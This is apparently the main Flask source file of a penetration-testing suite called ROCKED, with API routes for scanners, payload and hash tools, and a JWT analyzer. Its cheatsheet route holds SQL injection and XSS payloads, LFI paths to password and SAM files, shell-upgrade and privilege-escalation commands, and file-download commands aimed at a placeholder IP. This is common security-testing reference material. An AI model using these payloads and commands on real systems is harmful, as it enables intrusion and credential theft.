#!/usr/bin/env python3
"""
ROCKED v2.0 - Reconnaissance & Offensive Cybersecurity Kit for Enumeration & Detection
Flask-based web application with modern UI and advanced features.
"""

from flask import Flask, render_template, request, jsonify, Response, send_file
from flask_socketio import SocketIO, emit
import threading
import json
import os
import time
from datetime import datetime

# Import our tools
from tools.sqli_scanner import SQLiScanner
from tools.web_fingerprint import WebFingerprinter
from tools.enumerator import Enumerator
from tools.vuln_lookup import VulnLookup
from tools.payload_toolkit import PayloadToolkit
from tools.hash_toolkit import HashToolkit
from tools.jwt_analyzer import JWTAnalyzer
from tools.request_builder import RequestBuilder
from tools.report_generator import ReportGenerator

app = Flask(__name__)
app.config['SECRET_KEY'] = os.urandom(24).hex()
socketio = SocketIO(app, cors_allowed_origins="*", async_mode='threading')

# Initialize tools
sqli_scanner = SQLiScanner()
fingerprinter = WebFingerprinter()
enumerator = Enumerator()
vuln_lookup = VulnLookup()
payload_toolkit = PayloadToolkit()
hash_toolkit = HashToolkit()
jwt_analyzer = JWTAnalyzer()
request_builder = RequestBuilder()
report_generator = ReportGenerator()

# Session storage
sessions = {}
current_workspace = {
    'name': 'Default',
    'targets': [],
    'findings': [],
    'notes': ''
}


def emit_log(message, level='info', room=None):
    """Emit log message via WebSocket."""
    timestamp = datetime.now().strftime('%H:%M:%S')
    socketio.emit('log', {
        'message': message,
        'level': level,
        'timestamp': timestamp
    }, room=room)


# ============== ROUTES ==============

@app.route('/')
def index():
    """Main dashboard."""
    return render_template('index.html')


@app.route('/api/scan/sqli', methods=['POST'])
def scan_sqli():
    """Start SQL injection scan."""
    data = request.json
    url = data.get('url')
    methods = data.get('methods', {})

    def run_scan():
        emit_log(f"Starting SQLi scan on {url}", 'info')
        results = sqli_scanner.scan(url, methods, lambda msg, lvl: emit_log(msg, lvl))
        socketio.emit('scan_complete', {'type': 'sqli', 'results': results})
        current_workspace['findings'].append({
            'type': 'sqli',
            'target': url,
            'results': results,
            'timestamp': datetime.now().isoformat()
        })

    thread = threading.Thread(target=run_scan)
    thread.start()
    return jsonify({'status': 'started'})


@app.route('/api/scan/fingerprint', methods=['POST'])
def scan_fingerprint():
    """Start fingerprinting scan."""
    data = request.json
    url = data.get('url')
    options = data.get('options', {})

    def run_scan():
        emit_log(f"Fingerprinting {url}", 'info')
        results = fingerprinter.scan(url, options, lambda msg, lvl: emit_log(msg, lvl))
        socketio.emit('scan_complete', {'type': 'fingerprint', 'results': results})
        current_workspace['findings'].append({
            'type': 'fingerprint',
            'target': url,
            'results': results,
            'timestamp': datetime.now().isoformat()
        })

    thread = threading.Thread(target=run_scan)
    thread.start()
    return jsonify({'status': 'started'})


@app.route('/api/scan/enumerate', methods=['POST'])
def scan_enumerate():
    """Start enumeration scan."""
    data = request.json
    target = data.get('target')
    options = data.get('options', {})
    threads = data.get('threads', 10)

    def run_scan():
        emit_log(f"Enumerating {target}", 'info')
        results = enumerator.enumerate(target, options, threads, lambda msg, lvl: emit_log(msg, lvl))
        socketio.emit('scan_complete', {'type': 'enumerate', 'results': results})

    thread = threading.Thread(target=run_scan)
    thread.start()
    return jsonify({'status': 'started'})


@app.route('/api/scan/vuln', methods=['POST'])
def scan_vuln():
    """Search vulnerabilities."""
    data = request.json
    query = data.get('query')
    search_type = data.get('type', 'product')

    def run_search():
        emit_log(f"Searching vulnerabilities: {query}", 'info')
        results = vuln_lookup.search(query, search_type, {}, lambda msg, lvl: emit_log(msg, lvl))
        socketio.emit('scan_complete', {'type': 'vuln', 'results': results})

    thread = threading.Thread(target=run_search)
    thread.start()
    return jsonify({'status': 'started'})


@app.route('/api/scan/stop', methods=['POST'])
def stop_scan():
    """Stop all running scans."""
    enumerator.stop()
    emit_log("Scan stopped by user", 'warning')
    return jsonify({'status': 'stopped'})


# ============== PAYLOAD TOOLKIT ==============

@app.route('/api/payload/encode', methods=['POST'])
def encode_payload():
    """Encode payload."""
    data = request.json
    text = data.get('text', '')
    encoding = data.get('encoding', 'url')
    result = payload_toolkit.encode(text, encoding)
    return jsonify({'result': result})


@app.route('/api/payload/decode', methods=['POST'])
def decode_payload():
    """Decode payload."""
    data = request.json
    text = data.get('text', '')
    encoding = data.get('encoding', 'url')
    result = payload_toolkit.decode(text, encoding)
    return jsonify({'result': result})


@app.route('/api/payload/generate', methods=['POST'])
def generate_payloads():
    """Generate payloads for specific attack type."""
    data = request.json
    attack_type = data.get('type', 'sqli')
    options = data.get('options', {})
    payloads = payload_toolkit.generate(attack_type, options)
    return jsonify({'payloads': payloads})


# ============== HASH TOOLKIT ==============

@app.route('/api/hash/identify', methods=['POST'])
def identify_hash():
    """Identify hash type."""
    data = request.json
    hash_value = data.get('hash', '')
    results = hash_toolkit.identify(hash_value)
    return jsonify({'results': results})


@app.route('/api/hash/generate', methods=['POST'])
def generate_hash():
    """Generate hash from text."""
    data = request.json
    text = data.get('text', '')
    algorithm = data.get('algorithm', 'md5')
    result = hash_toolkit.generate(text, algorithm)
    return jsonify({'result': result})


# ============== JWT ANALYZER ==============

@app.route('/api/jwt/decode', methods=['POST'])
def decode_jwt():
    """Decode JWT token."""
    data = request.json
    token = data.get('token', '')
    result = jwt_analyzer.decode(token)
    return jsonify(result)


@app.route('/api/jwt/analyze', methods=['POST'])
def analyze_jwt():
    """Analyze JWT for vulnerabilities."""
    data = request.json
    token = data.get('token', '')
    result = jwt_analyzer.analyze(token)
    return jsonify(result)


# ============== REQUEST BUILDER ==============

@app.route('/api/request/send', methods=['POST'])
def send_request():
    """Send custom HTTP request."""
    data = request.json
    result = request_builder.send(
        url=data.get('url'),
        method=data.get('method', 'GET'),
        headers=data.get('headers', {}),
        body=data.get('body', ''),
        follow_redirects=data.get('followRedirects', True),
        timeout=data.get('timeout', 10)
    )
    return jsonify(result)


@app.route('/api/request/history', methods=['GET'])
def get_request_history():
    """Get request history."""
    return jsonify({'history': request_builder.history})


# ============== WORKSPACE ==============

@app.route('/api/workspace', methods=['GET'])
def get_workspace():
    """Get current workspace."""
    return jsonify(current_workspace)


@app.route('/api/workspace', methods=['POST'])
def update_workspace():
    """Update workspace."""
    data = request.json
    current_workspace.update(data)
    return jsonify({'status': 'updated'})


@app.route('/api/workspace/target', methods=['POST'])
def add_target():
    """Add target to workspace."""
    data = request.json
    target = data.get('target')
    if target and target not in current_workspace['targets']:
        current_workspace['targets'].append(target)
    return jsonify({'targets': current_workspace['targets']})


# ============== REPORT ==============

@app.route('/api/report/generate', methods=['POST'])
def generate_report():
    """Generate report from findings."""
    data = request.json
    format_type = data.get('format', 'html')
    report = report_generator.generate(current_workspace, format_type)
    return jsonify({'report': report})


@app.route('/api/report/download/<format_type>')
def download_report(format_type):
    """Download report file."""
    report = report_generator.generate(current_workspace, format_type)
    if format_type == 'html':
        return Response(report, mimetype='text/html',
                       headers={'Content-Disposition': 'attachment;filename=rocked_report.html'})
    return jsonify({'report': report})


# ============== CHEATSHEETS ==============

@app.route('/api/cheatsheet/<category>')
def get_cheatsheet(category):
    """Get cheatsheet for category."""
    cheatsheets = {
        'sqli': {
            'title': 'SQL Injection Cheatsheet',
            'sections': [
                {
                    'name': 'Authentication Bypass',
                    'items': [
                        "' OR '1'='1' --",
                        "' OR '1'='1' /*",
                        "admin' --",
                        "' OR 1=1 --",
                        "') OR ('1'='1",
                        "' OR ''='",
                    ]
                },
                {
                    'name': 'Union Based',
                    'items': [
                        "' UNION SELECT NULL --",
                        "' UNION SELECT NULL,NULL --",
                        "' UNION SELECT @@version --",
                        "' UNION SELECT table_name FROM information_schema.tables --",
                        "' UNION SELECT column_name FROM information_schema.columns WHERE table_name='users' --"
                    ]
                },
                {
                    'name': 'Error Based',
                    'items': [
                        "' AND 1=CONVERT(int,@@version) --",
                        "' AND extractvalue(1,concat(0x7e,version())) --",
                        "' AND updatexml(1,concat(0x7e,version()),1) --"
                    ]
                },
                {
                    'name': 'Time Based',
                    'items': [
                        "'; WAITFOR DELAY '0:0:5' --",
                        "' AND SLEEP(5) --",
                        "' AND pg_sleep(5) --",
                        "'; SELECT SLEEP(5) --"
                    ]
                },
                {
                    'name': 'Database Specific',
                    'items': [
                        "MySQL: SELECT @@version",
                        "MSSQL: SELECT @@version",
                        "PostgreSQL: SELECT version()",
                        "Oracle: SELECT * FROM v$version",
                        "SQLite: SELECT sqlite_version()"
                    ]
                }
            ]
        },
        'xss': {
            'title': 'XSS Cheatsheet',
            'sections': [
                {
                    'name': 'Basic Payloads',
                    'items': [
                        "<script>alert('XSS')</script>",
                        "<img src=x onerror=alert('XSS')>",
                        "<svg onload=alert('XSS')>",
                        "<body onload=alert('XSS')>",
                        "javascript:alert('XSS')"
                    ]
                },
                {
                    'name': 'Filter Bypass',
                    'items': [
                        "<ScRiPt>alert('XSS')</ScRiPt>",
                        "<script>alert(String.fromCharCode(88,83,83))</script>",
                        "<img src=x onerror=alert`XSS`>",
                        "<svg/onload=alert('XSS')>",
                        "<<script>alert('XSS');//<</script>"
                    ]
                },
                {
                    'name': 'DOM Based',
                    'items': [
                        "#<img src=x onerror=alert('XSS')>",
                        "javascript:alert(document.domain)",
                        "data:text/html,<script>alert('XSS')</script>"
                    ]
                }
            ]
        },
        'lfi': {
            'title': 'LFI/RFI Cheatsheet',
            'sections': [
                {
                    'name': 'Basic LFI',
                    'items': [
                        "../../../etc/passwd",
                        "....//....//....//etc/passwd",
                        "..%2f..%2f..%2fetc/passwd",
                        "/etc/passwd%00",
                        "php://filter/convert.base64-encode/resource=index.php"
                    ]
                },
                {
                    'name': 'Windows',
                    'items': [
                        "..\\..\\..\\windows\\system32\\config\\sam",
                        "C:\\Windows\\System32\\config\\SAM",
                        "..\\..\\..\\windows\\repair\\sam"
                    ]
                },
                {
                    'name': 'Log Poisoning',
                    'items': [
                        "/var/log/apache2/access.log",
                        "/var/log/apache2/error.log",
                        "/var/log/nginx/access.log",
                        "/proc/self/environ"
                    ]
                }
            ]
        },
        'commands': {
            'title': 'Useful Commands',
            'sections': [
                {
                    'name': 'Reconnaissance',
                    'items': [
                        "nmap -sC -sV -oN scan.txt <target>",
                        "gobuster dir -u <url> -w /usr/share/wordlists/dirb/common.txt",
                        "ffuf -u <url>/FUZZ -w wordlist.txt",
                        "nikto -h <target>",
                        "whatweb <target>"
                    ]
                },
                {
                    'name': 'Exploitation',
                    'items': [
                        "sqlmap -u '<url>' --dbs",
                        "wpscan --url <target> -e ap,at,u",
                        "searchsploit <product>",
                        "msfconsole -q -x 'search <exploit>'"
                    ]
                },
                {
                    'name': 'Post Exploitation',
                    'items': [
                        "python3 -c 'import pty;pty.spawn(\"/bin/bash\")'",
                        "export TERM=xterm",
                        "find / -perm -4000 2>/dev/null",
                        "sudo -l",
                        "cat /etc/crontab"
                    ]
                },
                {
                    'name': 'File Transfers',
                    'items': [
                        "python3 -m http.server 8000",
                        "wget http://<ip>:8000/file",
                        "curl http://<ip>:8000/file -o file",
                        "certutil -urlcache -f http://<ip>/file file"
                    ]
                }
            ]
        },
        'privesc': {
            'title': 'Privilege Escalation',
            'sections': [
                {
                    'name': 'Linux Enumeration',
                    'items': [
                        "uname -a",
                        "cat /etc/os-release",
                        "sudo -l",
                        "find / -perm -4000 2>/dev/null",
                        "getcap -r / 2>/dev/null",
                        "cat /etc/crontab",
                        "ls -la /etc/cron*"
                    ]
                },
                {
                    'name': 'Windows Enumeration',
                    'items': [
                        "systeminfo",
                        "whoami /priv",
                        "net user",
                        "netstat -ano",
                        "schtasks /query /fo LIST /v",
                        "wmic service get name,pathname"
                    ]
                },
                {
                    'name': 'Tools',
                    'items': [
                        "Linux: linpeas.sh, linux-exploit-suggester.sh",
                        "Windows: winPEAS.exe, PowerUp.ps1",
                        "Both: PEASS-ng suite"
                    ]
                }
            ]
        }
    }
    return jsonify(cheatsheets.get(category, {'title': 'Not Found', 'sections': []}))


# ============== WEBSOCKET EVENTS ==============

@socketio.on('connect')
def handle_connect():
    """Handle client connection."""
    emit('connected', {'status': 'connected'})


@socketio.on('disconnect')
def handle_disconnect():
    """Handle client disconnection."""
    pass


if __name__ == '__main__':
    print("""
    ╔═══════════════════════════════════════════════════════════╗
    ║                                                           ║
    ║   🚀 ROCKED v2.0 - Penetration Testing Suite             ║
    ║   ─────────────────────────────────────────────────────   ║
    ║   Starting server on http://127.0.0.1:5000                ║
    ║                                                           ║
    ║   Press Ctrl+C to stop                                    ║
    ║                                                           ║
    ╚═══════════════════════════════════════════════════════════╝
    """)
    socketio.run(app, host='127.0.0.1', port=5000, debug=True)
